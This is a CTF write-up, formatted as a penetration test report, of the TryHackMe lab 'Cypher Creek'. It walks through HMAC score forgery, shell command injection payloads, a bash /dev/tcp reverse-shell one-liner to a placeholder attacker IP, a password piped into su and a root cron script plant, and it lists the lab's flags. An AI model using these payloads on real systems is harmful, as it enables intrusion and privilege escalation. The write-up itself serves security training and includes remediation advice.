# 🏴‍☠️ TryHackMe — Cypher Creek: The Yeti's Ransom Portal

**Penetration Testing Report**

| | |
|---|---|
| **Target** | `10.48.155.240` |
| **Classification** | CTF / Training Lab (TryHackMe) |
| **Difficulty** | Medium |
| **Date** | _add date_ |
| **Tester** | _your name / handle_ |
| **Status** | ✅ Fully compromised — root access achieved |

```text
       _   _      _   _            _       _             
      | | | | ___| |_| |_ ___     / \   _ __(_)_ __ ___  
      | |_| |/ _ \ __| __/ _ \   / _ \ | '__| | '_ ` _ \ 
      |  _  |  __/ |_| || (_) | / ___ \| |  | | | | | | |
      |_| |_|\___|\__|\__\___/ /_/   \_\_|  |_|_| |_| |_|

       > TARGET: 10.48.155.240
       > ENTRY POINT: PORT 31337 (WERKZEUG HTTPD)
       > RESULT: ROOT ACCESS — ALL FLAGS CAPTURED
```

---

## 📜 Table of Contents

1. [Executive Summary](#-executive-summary)
2. [Scope & Methodology](#-scope--methodology)
3. [Reconnaissance](#-reconnaissance)
4. [Finding 1 — Client-Side Score Validation Bypass](#-finding-1--client-side-score-validation-bypass)
5. [Finding 2 — OS Command Injection](#-finding-2--os-command-injection)
6. [Pivot — Working Around Egress Filtering](#-pivot--working-around-egress-filtering)
7. [Finding 3 — Sensitive Information Disclosure](#-finding-3--sensitive-information-disclosure)
8. [Finding 4 — Predictable Password Generation](#-finding-4--predictable-password-generation)
9. [Finding 5 — Insecure Cron-Based Privilege Escalation](#-finding-5--insecure-cron-based-privilege-escalation)
10. [Attack Chain Summary](#-attack-chain-summary)
11. [Flags Captured](#-flags-captured)
12. [Remediation Recommendations](#-remediation-recommendations)
13. [Key Takeaways](#-key-takeaways)

---

## 🧾 Executive Summary

The **Cypher Creek Ransom Portal** was assessed as part of a TryHackMe training exercise. The application presented itself as an unbeatable "clicker game" gating access to a file-recovery vault. Through a chain of five distinct vulnerabilities — a forgeable client-side signature, OS command injection, sensitive file disclosure, a predictable password-generation scheme, and an insecure cron job — full `root` access was obtained on the target host without ever requiring the game to be played as intended.

The assessment demonstrates a complete **low-privilege-to-root attack chain**, and is a practical illustration of why client-side trust, unsanitized shell input, and predictable secrets remain some of the most damaging classes of vulnerability in real-world applications.

| Severity | Count |
|---|---|
| 🔴 Critical | 2 |
| 🟠 High | 2 |
| 🟡 Medium | 1 |

---

## 🎯 Scope & Methodology

**In scope:** `10.48.155.240` (web application on port `31337`, SSH on port `22`)

Methodology followed a standard black-box web/network pentest flow:

1. Reconnaissance & service enumeration
2. Web application mapping (directory brute-forcing, client-side code review)
3. Vulnerability identification & exploitation
4. Post-exploitation enumeration
5. Privilege escalation
6. Root cause analysis & reporting

**Tools used:** Nmap, Gobuster, Burp Suite, a local Python HTTP server (for egress testing), standard Linux CLI utilities (`openssl`/`python3` for HMAC and hashing, `su`, `cron`).

---

## 🔍 Reconnaissance

An Nmap scan of the target revealed two open ports:

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 9.6p1 |
| 31337/tcp | HTTP | Werkzeug httpd 3.1.9 (Python 3.12.3) |

A Gobuster directory scan against the web service uncovered a hidden, authentication-gated endpoint:

```text
/vault   (Status: 302)  [--> /]
```

Visiting the site presented **The Yeti's Ransom Portal** — a game-gated file recovery service, framed around an in-universe narrative in which no visitor had ever beaten the Yeti's game to recover their files.

> ![The Yeti's Ransom Portal — landing page and game](images/01-portal-overview.png)
> *The vault-unlock game: a Yeti icon flashes in a 3×3 grid for a shrinking time window each round.*

---

## 🕹️ Finding 1 — Client-Side Score Validation Bypass

**Severity:** 🔴 Critical · **CWE-602** (Client-Side Enforcement of Server-Side Security)

The vault-unlock game required clicking a target that appeared for a shrinking time window (eventually ~10ms), making a legitimate win effectively impossible for a human player.

Reviewing the client-side JavaScript revealed the score submission was "protected" by an HMAC-SHA256 signature — generated using a **secret hardcoded in client-side code**:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
}
```

Because the signing secret ships to every client, any score — and a valid signature for it — can be forged locally, with no need to interact with the game at all.

**Exploitation:**

Using Burp Suite to intercept the `POST /api/score` request, the score field and its corresponding HMAC were recalculated and replaced:

| Score | HMAC-SHA256 Signature |
|---|---|
| `1` (legitimate) | `6c80b5b9…` |
| `100` (forged) | `ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9` |

The server accepted the forged request and unlocked the vault.

> ![Burp Suite — intercepted score submission](images/02-burp-score-request.png)
> *Intercepting the `POST /api/score` request in Burp Suite. The `score` and `sig` fields were recalculated client-side and replaced before forwarding.*

Forwarding a forged request with a high score and its matching HMAC unlocked the vault and surfaced the first flag directly on the page:

> ![Vault unlocked with Flag 1 and the File Recovery panel](images/03-vault-unlocked.png)
> *The forged signature was accepted — the vault opens and Flag 1 is revealed.*

**🚩 Flag:** `THM{never_trust_a_client_side_scoreboard}`

---

## 💉 Finding 2 — OS Command Injection

**Severity:** 🔴 Critical · **CWE-78** (OS Command Injection)

The unlocked **File Recovery** panel accepted a "household name" (e.g. `creekside_inn`), which the backend passed to a shell script:

```bash
/opt/cypher-stream/recover.sh creekside_inn
```

A SQL-injection-style payload was tried first and ruled out the backend as a database-driven lookup — the input was clearly being passed to a shell script, not a query:

**Payload:** `' OR 1=1 --`

> ![Failed SQL injection attempt](images/04-sqli-attempt.png)
> *The payload caused `recover.sh` to exit non-zero, confirming the input reaches a shell script rather than a database query.*

Pivoting to a shell metacharacter confirmed the input was concatenated directly into a shell command rather than passed as a sanitized argument:

**Payload:** `creekside_inn; id`

```text
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

This confirmed arbitrary **remote code execution (RCE)** as the `relay` user.

> ![Command injection proof via `id`](images/05-command-injection.png)
> *Command injection confirmed — `id` executes and returns the `relay` user's context.*

> ![Flag 2 recovered from user.txt](images/06-user-flag.png)
> *Reading `/home/relay/user.txt` through the injection point.*

**🚩 Flag:** `THM{the_stream_gives_up_its_files}` — recovered from `/home/relay/user.txt`

---

## 🥊 Pivot — Working Around Egress Filtering

With RCE established, standard reverse-shell payloads were attempted:

- `bash -c 'bash -i >& /dev/tcp/<attacker_ip>/12345 0>&1'`
- Base64-encoded variants
- Multiple listener ports (80, 443, 12345)

All attempts failed. Two root causes were identified:

1. Werkzeug's request handler enforced a short execution timeout on the spawned `subprocess`, killing the child process tree before a shell could stabilize.
2. A test callback to a local Python HTTP server confirmed **all outbound TCP traffic from the target was firewalled**.

**Pivot strategy:** rather than chase an interactive shell, the injection point was used directly as a **blind/semi-interactive RCE interface** — each command's output was captured and printed straight back into the HTTP response.

> 💡 **Tip:** Reading `/home/relay/.bash_history` surfaced commands used during box setup, which hinted at the next step (`su operator`) and materially sped up the assessment.

> ![Enumeration commands recovered from bash history](images/07-history-enum.png)
> *A trail of setup/enumeration commands — including `cat flag_enum.txt`, `cat keygen.py`, and `su operator` — pulled straight from shell history.*

---

## 📂 Finding 3 — Sensitive Information Disclosure

**Severity:** 🟡 Medium · **CWE-200** (Exposure of Sensitive Information)

A world-readable enumeration file was discovered and read via the injection point:

**Payload:** `creekside_inn; cat /opt/cypher-stream/flag_enum.txt`

> ![Flag 3 disclosed via enumeration file](images/08-flag-enum-disclosure.png)
> *Reading the enumeration file directly through the injection point.*

**🚩 Flag:** `THM{the_key_was_hiding_in_the_comments}`

---

## 🔑 Finding 4 — Predictable Password Generation

**Severity:** 🟠 High · **CWE-330** (Use of Insufficiently Random Values)

`.bash_history` referenced escalation via `su operator`. The key-generation logic was recovered:

**Payload:** `creekside_inn; cat /opt/cypher-stream/keygen.py`

> ![Keygen source disclosure](images/09-keygen-source.png)
> *Source code revealing the password derivation scheme — including a code comment warning not to leak the salt.*

The script revealed that the `operator` password was derived as:

```
password = SHA256(hostname + "ransommit-cypher-2026")[:16]
```

Since the salt was static and the hostname was already known from the shell, the password was regenerated directly on the box:

```bash
python3 /opt/cypher-stream/keygen.py
# → 88986b5ea2e6d9c5
```

> ![Operator password regenerated on-target](images/10-password-hash.png)
> *Running the recovered keygen script directly on the box to regenerate the current password.*

Because no interactive TTY was available, the recovered credential was piped non-interactively into `su`:

**Payload:**
```bash
creekside_inn; echo "88986b5ea2e6d9c5" | su operator -c "cat /home/operator/operator.txt"
```

> ![Flag 4 recovered as the operator user](images/11-operator-flag.png)
> *Credential piped non-interactively into `su`, yielding operator-level file access and Flag 4.*

**🚩 Flag:** `THM{same_recipe_every_time}`

---

## 💀 Finding 5 — Insecure Cron-Based Privilege Escalation

**Severity:** 🔴 Critical · **CWE-250** (Execution with Unnecessary Privileges)

Enumeration as `operator` revealed a maintenance convention: any script dropped into `~/maintenance/` was picked up and executed by a **root-owned cron job** within seconds — with no validation of its origin or contents.

Since only web-based (non-interactive) RCE was available, the payload was staged and deployed in three steps, each run as a single injected command:

**Step 1 — stage the payload as `relay`:**
```bash
creekside_inn; echo "cp /root/root.txt /tmp/root.txt; chmod 644 /tmp/root.txt" > /tmp/pwn.sh; chmod +x /tmp/pwn.sh
```

**Step 2 — deliver it into the cron-watched directory as `operator`:**
```bash
creekside_inn; printf "88986b5ea2e6d9c5\n" | su operator -s /bin/bash -c "mkdir -p /home/operator/maintenance; cp /tmp/pwn.sh /home/operator/maintenance/pwn.sh; chmod +x /home/operator/maintenance/pwn.sh"
```

**Step 3 — wait for the cron cycle (~15–20s), then read the result:**
```bash
creekside_inn; cat /tmp/root.txt
```

> ![Root flag captured](images/12-root-flag.png)
> *Root flag read back via the web-based RCE interface — the cron job ran the planted script as root.*

**🚩 Flag:** `THM{the_yeti_trusted_too_soon}`

---

## 🔗 Attack Chain Summary

```text
Forged HMAC signature (client-side secret)
        │
        ▼
Vault unlocked → File Recovery form
        │
        ▼
OS Command Injection  →  RCE as "relay"
        │
        ▼
Egress filtered → pivot to web-based RCE as C2 channel
        │
        ▼
.bash_history + keygen.py disclosure
        │
        ▼
Predictable password → privilege escalation to "operator"
        │
        ▼
Insecure cron "maintenance" directory
        │
        ▼
Arbitrary script execution as root → ROOT
```

---

## 🏁 Flags Captured

| # | Flag | Source |
|---|---|---|
| 1 | `THM{never_trust_a_client_side_scoreboard}` | Web UI (Vault unlock) |
| 2 | `THM{the_stream_gives_up_its_files}` | `/home/relay/user.txt` |
| 3 | `THM{the_key_was_hiding_in_the_comments}` | `/opt/cypher-stream/flag_enum.txt` |
| 4 | `THM{same_recipe_every_time}` | `/home/operator/operator.txt` |
| 5 | `THM{the_yeti_trusted_too_soon}` | `/root/root.txt` |

---

## 🛠️ Remediation Recommendations

| Finding | Recommendation |
|---|---|
| Client-side HMAC secret | Never trust client-submitted scores or state. Validate game outcomes entirely server-side; if signing is required, keep the key server-only. |
| Command injection | Never concatenate user input into a shell string. Use parameterized subprocess calls (e.g. `subprocess.run([...], shell=False)`) with strict input allow-listing. |
| Sensitive file exposure | Ensure application and internal files are not readable by low-privilege service accounts; apply least-privilege file permissions. |
| Predictable password derivation | Avoid deriving credentials from static, discoverable inputs (hostname + hardcoded salt). Use securely generated, randomly salted credentials or a secrets manager. |
| Insecure cron automation | Never auto-execute files dropped by lower-privileged users. Validate script provenance, run with least privilege, and avoid wildcard "pick up anything" automation patterns. |

---

## 🧠 Key Takeaways

- **Never trust client-side validation or embedded secrets.** Anything shipped to the browser can be extracted and forged.
- **Sanitize shell input rigorously.** Passing user input to a shell without strict argument separation is one of the most common roots of full compromise.
- **A blocked reverse shell isn't a dead end.** When egress is filtered and timeouts kill interactive shells, the vulnerable interface itself can serve as a C2 channel.
- **Predictable secrets are not secrets.** Deriving credentials from static, guessable inputs is functionally equivalent to hardcoding them.
- **Privilege boundaries must be enforced by the OS, not convention.** A cron job that blindly executes anything dropped into a shared directory erases the privilege boundary between the accounts involved.

---

---

*This report documents a training exercise completed on TryHackMe for educational purposes. Techniques described apply only to the lab environment in which they were performed.*
